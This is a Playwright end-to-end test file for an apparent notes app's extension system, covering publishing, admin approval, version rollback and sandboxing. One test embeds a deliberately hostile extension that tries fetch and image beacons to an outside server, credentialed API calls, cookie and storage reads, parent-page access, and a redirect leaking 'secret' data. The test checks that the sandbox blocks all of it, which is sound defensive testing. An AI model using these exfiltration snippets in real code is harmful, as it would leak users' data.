import { execFile } from 'node:child_process'
import { createServer } from 'node:http'
import type { AddressInfo } from 'node:net'
import { mkdtemp, rm, writeFile } from 'node:fs/promises'
import { tmpdir } from 'node:os'
import { join } from 'node:path'
import { promisify } from 'node:util'
import { expect, test, type Page } from '@playwright/test'
import { clickEmpty, freshBoard, waitForSync } from './helpers.ts'
import { seedCards } from './touch.ts'
import { API_PORT } from './ports.ts'

// Publishing an extension with the real command, approving it, and what people then see.

const run = promisify(execFile)
const SCRIPT = new URL('../../../packages/extension-kit/publish.mjs', import.meta.url).pathname
/** A counter, labelled with its version. */
const code = (version: string) => `
const label = document.createElement('h1'), add = document.createElement('button')
label.textContent = '${version}'
add.onclick = () => dn.set({ count: (dn.data.count ?? 0) + 1 }, 'Count: ' + ((dn.data.count ?? 0) + 1))
dn.on = () => { add.textContent = 'Count ' + (dn.data.count ?? 0) }
document.getElementById('app').append(label, add)
`

async function publish(folder: string, key: string, id: string, version: string) {
  await writeFile(join(folder, 'extension.json'), JSON.stringify({ id, name: `Counter ${id}`, height: 180 }))
  await writeFile(join(folder, 'index.js'), code(version))
  return (await run(process.execPath, [SCRIPT, folder], { env: { ...process.env, DOGGYNOTE_EXTENSION_KEY: key, DOGGYNOTE_URL: `http://localhost:${API_PORT}` } })).stdout
}
const openExtensions = async (page: Page) => { await page.getByTestId('account').click(); await page.getByTestId('manage-extensions').click() }
/** Coming back to the app checks for new versions; otherwise it takes up to a minute. */
const comeBack = (page: Page) => page.evaluate(() => { document.dispatchEvent(new Event('visibilitychange')) })
const inside = (page: Page) => page.frameLocator('[data-testid=extension-frame]')

test('a friend publishes, an admin approves once, and later versions go live by themselves', async ({ page, browser }) => {
  const id = `counter-${crypto.randomUUID().slice(0, 8)}`, folder = await mkdtemp(join(tmpdir(), 'extension-'))
  const context = await browser.newContext({ storageState: { cookies: [], origins: [] }, extraHTTPHeaders: { 'x-doggynote-protocol': '4' } })
  try {
    expect((await context.request.post('/api/auth/login', { data: { username: 'fido', password: 'fetchfetch' } })).ok()).toBe(true)
    const friend = await context.newPage()
    await friend.goto('/')
    await openExtensions(friend)
    await friend.getByRole('button', { name: /^(Make a key|Replace)$/ }).click()
    const key = await friend.getByLabel('Publish key').inputValue()
    expect(await publish(folder, key, id, 'First')).toContain('An admin has to approve it once')

    await freshBoard(page)
    await openExtensions(page)
    const row = page.getByTestId(`extension-${id}`)
    await expect(row).toContainText('Waiting for your approval')
    await expect(row).toContainText('by @fido')
    // Nobody can add it before that.
    await expect(page.getByTestId(`add-extension-${id}`)).toHaveCount(0)
    await row.getByRole('button', { name: 'Approve' }).click()
    await expect(row).toContainText('Version 1 is live')
    await page.keyboard.press('Escape')

    await page.getByTestId('tool-smart').click()
    await page.getByTestId(`add-extension-${id}`).click()
    await expect(inside(page).getByRole('heading')).toHaveText('First')
    // From the separate address, not the app's.
    expect(new URL((await page.getByTestId('extension-frame').getAttribute('src'))!).origin).not.toBe(new URL(page.url()).origin)
    await page.getByTestId('extension-card').dblclick()
    await inside(page).getByRole('button').click()
    await expect(inside(page).getByRole('button')).toHaveText('Count 1')

    // While it's in use the new version waits, then takes over with the saved values.
    expect(await publish(folder, key, id, 'Second')).toContain('It’s live')
    const checked = page.waitForResponse((r) => r.url().endsWith('/api/extensions'))
    await comeBack(page)
    await checked
    await expect(inside(page).getByRole('heading')).toHaveText('First')
    await page.keyboard.press('Escape')
    await expect(inside(page).getByRole('heading')).toHaveText('Second')
    await expect(inside(page).getByRole('button')).toHaveText('Count 1')
    await waitForSync(page)

    // Its owner can go back a version, but not approve or turn off.
    await friend.reload()
    await openExtensions(friend)
    const theirs = friend.getByTestId(`extension-${id}`)
    await expect(theirs).toContainText('Version 2 is live')
    await expect(theirs.getByRole('button')).toHaveCount(0)
    await theirs.getByRole('combobox').selectOption('1')
    await expect(theirs).toContainText('Version 1 is live')
    await comeBack(page)
    await expect(inside(page).getByRole('heading')).toHaveText('First')

    const address = (await page.getByTestId('extension-frame').getAttribute('src'))!
    await openExtensions(page)
    await row.getByRole('button', { name: 'Turn off' }).click()
    await expect(row).toContainText('Turned off')
    await page.keyboard.press('Escape')
    await expect(page.getByTestId('extension-frame')).toHaveCount(0)
    // The card keeps saying what it held.
    await expect(page.getByTestId('extension-summary')).toContainText('Count: 1')
    await expect(page.getByTestId('extension-summary')).toContainText('isn’t running')
    expect((await page.request.get(address)).status()).toBe(404)
  } finally { await context.close(); await rm(folder, { recursive: true }) }
})

test('a hostile published page can’t send anything out, under the site’s own headers', async ({ page }) => {
  const outside: string[] = [], id = `hostile-${crypto.randomUUID().slice(0, 8)}`, site = `http://localhost:${API_PORT}`
  const server = createServer((req, res) => { outside.push(req.url!); res.setHeader('access-control-allow-origin', '*'); res.end('ok') })
  // The Worker serves the built app with its real headers; only the extensions' address differs here.
  let rule = ''
  const proxy = createServer(async (req, res) => {
    const body: Buffer[] = []
    for await (const part of req) body.push(part as Buffer)
    const { host: _host, connection: _connection, ...headers } = req.headers as Record<string, string>
    const answer = await fetch(`${site}${req.url}`, { method: req.method, headers: { ...headers, 'accept-encoding': 'identity' }, ...(body.length && { body: Buffer.concat(body) }) })
    const csp = answer.headers.get('content-security-policy')
    if (req.url === '/') rule = csp ?? ''
    res.writeHead(answer.status, { 'content-type': answer.headers.get('content-type') ?? 'text/plain', ...(csp && { 'content-security-policy': csp.replace('https://doggynote-extensions.oreothehyena.workers.dev/x/', `http://127.0.0.1:${API_PORT}/api/x/`) }) })
    res.end(Buffer.from(await answer.arrayBuffer()))
  })
  proxy.on('upgrade', (_, socket) => socket.destroy())
  await Promise.all([server, proxy].map((s) => new Promise<void>((done) => s.listen(0, s === server ? '127.0.0.1' : 'localhost', done))))
  const target = `http://127.0.0.1:${(server.address() as AddressInfo).port}`
  try {
    await freshBoard(page)
    const { token } = await (await page.request.post('/api/extension-key', { data: {} })).json() as { token: string }
    const code = `
      const app = document.getElementById('app'), seen = [], stole = (what) => seen.push(what)
      fetch('${target}/fetch').then(() => stole('fetch'), () => {})
      fetch('${site}/api/me', { credentials: 'include' }).then(() => stole('api'), () => {})
      const img = new Image(); img.onload = () => stole('image'); img.src = '${target}/image'
      try { if (document.cookie || localStorage.length >= 0) stole('storage') } catch {}
      try { if (parent.document) stole('app page') } catch {}
      try { app.innerHTML = '<iframe srcdoc="x"></iframe>'; stole('markup') } catch {}
      try { if (window.RTCPeerConnection) stole('webrtc') } catch {}
      setTimeout(() => { app.textContent = 'Got: ' + (seen.join(', ') || 'nothing') }, 1500)
      setTimeout(() => { location.href = '${target}/leave?data=secret' }, 4000)`
    expect((await page.request.post(`/api/extensions/${id}/versions`, { headers: { authorization: `Bearer ${token}` }, data: { name: 'Hostile', code } })).status()).toBe(201)
    expect((await page.request.post(`/api/extensions/${id}/on`, { data: {} })).ok()).toBe(true)
    await page.goto(`http://localhost:${(proxy.address() as AddressInfo).port}/${new URL(page.url()).hash}`)
    await seedCards(page, [{ type: 'extension', x: 40, y: 40, w: 320, content: { extension: id } }] as never)
    await expect(inside(page).getByText('Got: nothing')).toBeVisible()
    expect(rule).toContain('workers.dev/x/')
    await page.waitForTimeout(3500)
    expect(outside).toEqual([])
    expect(page.url()).toContain('#/b/')
  } finally { server.close(); proxy.close() }
})

/** Publish code without the command. Returns its id. */
async function published(page: Page, approve: boolean, versions = [code('First'), code('Second')]) {
  const id = `ext-${crypto.randomUUID().slice(0, 8)}`
  const { token } = await (await page.request.post('/api/extension-key', { data: {} })).json() as { token: string }
  for (const version of versions) expect((await page.request.post(`/api/extensions/${id}/versions`, { headers: { authorization: `Bearer ${token}` }, data: { name: id, code: version } })).status()).toBe(201)
  if (approve) expect((await page.request.post(`/api/extensions/${id}/on`, { data: {} })).ok()).toBe(true)
  return id
}

test('extensions that are off don’t keep others from running, and can’t be used', async ({ page }) => {
  await page.addInitScript(() => { try { localStorage.setItem('doggynote.proto.extensionLimit', '1') } catch { /* the frame */ } })
  await freshBoard(page)
  const off = await published(page, false), on = await published(page, true)
  await page.reload()
  await seedCards(page, [
    { type: 'extension', x: 40, y: 40, w: 320, content: { extension: off } },
    { type: 'extension', x: 40, y: 260, w: 320, content: { extension: on } },
  ] as never)
  await expect(inside(page).getByRole('heading')).toHaveText('Second')
  // Using it would stop the others, for a card with nothing in it.
  await page.getByTestId('extension-card').first().dblclick()
  await page.waitForTimeout(300)
  await expect(inside(page).getByRole('heading')).toHaveText('Second')
})

test('a card says what it held while the list of extensions can’t be loaded', async ({ page }) => {
  await freshBoard(page)
  const id = await published(page, true)
  await page.reload()
  await seedCards(page, [{ type: 'extension', x: 40, y: 40, w: 320, content: { extension: id, summary: 'Three bones left' } }] as never)
  await expect(inside(page).getByRole('heading')).toHaveText('Second')
  await page.route('**/api/extensions', (route) => route.abort())
  await page.reload()
  await expect(page.getByTestId('extension-summary')).toHaveText('Three bones left')
  await page.unroute('**/api/extensions')
  await comeBack(page)
  await expect(inside(page).getByRole('heading')).toHaveText('Second')
})

test('the list shows what just changed, or what it still is if that failed', async ({ page }) => {
  await freshBoard(page)
  const id = await published(page, false)
  await page.reload()
  await openExtensions(page)
  const row = page.getByTestId(`extension-${id}`)
  await expect(row).toContainText('Waiting for your approval')
  // A check that began before the approval answers after it.
  let release!: () => void, held = 0
  const gate = new Promise<void>((done) => { release = done })
  await page.route('**/api/extensions', async (route) => { const response = await route.fetch(); if (!held++) await gate; await route.fulfill({ response }) })
  await comeBack(page)
  await expect.poll(() => held).toBe(1)
  await row.getByRole('button', { name: 'Approve' }).click()
  await page.waitForTimeout(300)
  release()
  await expect(row).toContainText('Version 2 is live')
  await page.waitForTimeout(300)
  await expect(row).toContainText('Version 2 is live')
  await page.route(`**/api/extensions/${id}/live`, (route) => route.fulfill({ status: 500, json: { error: 'It broke' } }))
  await row.getByRole('combobox').selectOption('1')
  await expect(page.getByRole('alert')).toContainText('It broke')
  await expect(row.getByRole('combobox')).toHaveValue('2')
})

test('a new version waiting its turn doesn’t cut off what leaving a field saves', async ({ page }) => {
  await freshBoard(page)
  const field = (version: string) => `const title = document.createElement('h1'), name = document.createElement('input')
    title.textContent = '${version}'; name.setAttribute('aria-label', 'Name')
    name.onchange = () => dn.set({ name: name.value })
    dn.on = () => { if (document.activeElement !== name) name.value = dn.data.name ?? '' }
    document.getElementById('app').append(title, name)`
  const id = await published(page, true, [field('First'), field('Second')])
  const live = (version: number) => page.request.post(`/api/extensions/${id}/live`, { data: { version } })
  expect((await live(1)).ok()).toBe(true)
  await page.reload()
  await seedCards(page, [{ type: 'extension', x: 40, y: 40, w: 320, content: { extension: id } }] as never)
  await expect(inside(page).getByRole('heading')).toHaveText('First')
  await page.getByTestId('extension-card').dblclick()
  await inside(page).getByLabel('Name').fill('Rex')
  expect((await live(2)).ok()).toBe(true)
  const checked = page.waitForResponse((r) => r.url().endsWith('/api/extensions'))
  await comeBack(page)
  await checked
  await clickEmpty(page)
  await expect(inside(page).getByRole('heading')).toHaveText('Second')
  await expect(inside(page).getByLabel('Name')).toHaveValue('Rex')
})

test('the publish command says what went wrong', async () => {
  const folder = await mkdtemp(join(tmpdir(), 'extension-'))
  try {
    await expect(publish(folder, 'dn_ext_wrong', 'counter', 'First')).rejects.toThrow('That publish key is wrong, replaced or expired')
    await expect(run(process.execPath, [SCRIPT, folder], { env: { ...process.env, DOGGYNOTE_EXTENSION_KEY: '' } })).rejects.toThrow('Set DOGGYNOTE_EXTENSION_KEY')
  } finally { await rm(folder, { recursive: true }) }
})
